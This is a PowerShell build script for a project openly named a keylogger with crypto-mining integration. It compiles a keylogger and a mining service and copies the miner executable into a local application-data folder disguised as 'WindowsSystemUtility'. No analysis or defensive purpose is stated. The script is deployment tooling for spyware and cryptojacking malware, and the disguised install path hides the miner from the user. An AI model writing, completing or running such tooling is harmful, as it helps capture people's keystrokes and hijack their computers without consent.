# Build script for KeyLogger with Mining Service

Write-Host "Building KeyLogger with Crypto Mining Integration..." -ForegroundColor Green

# Build the main keylogger project
Write-Host "Building main KeyLogger project..." -ForegroundColor Yellow
dotnet build KeyLogger/KeyLogger.csproj -c Release

# Build the mining service project  
Write-Host "Building Mining Service project..." -ForegroundColor Yellow
dotnet build MiningService/MiningService.csproj -c Release

# Copy the mining service to the keylogger directory
$installDir = Join-Path $env:LOCALAPPDATA "WindowsSystemUtility"
if (!(Test-Path $installDir)) {
    New-Item -ItemType Directory -Path $installDir -Force
}

# Copy the mining service executable
$miningServiceSource = "MiningService/bin/Release/net48/MiningService.exe"
$miningServiceDest = Join-Path $installDir "MiningService.exe"

if (Test-Path $miningServiceSource) {
    Copy-Item -Path $miningServiceSource -Destination $miningServiceDest -Force
    Write-Host "Copied MiningService.exe to installation directory" -ForegroundColor Green
} else {
    Write-Host "MiningService.exe not found. Make sure to build the mining service project first." -ForegroundColor Red
}

Write-Host "Build completed successfully!" -ForegroundColor Green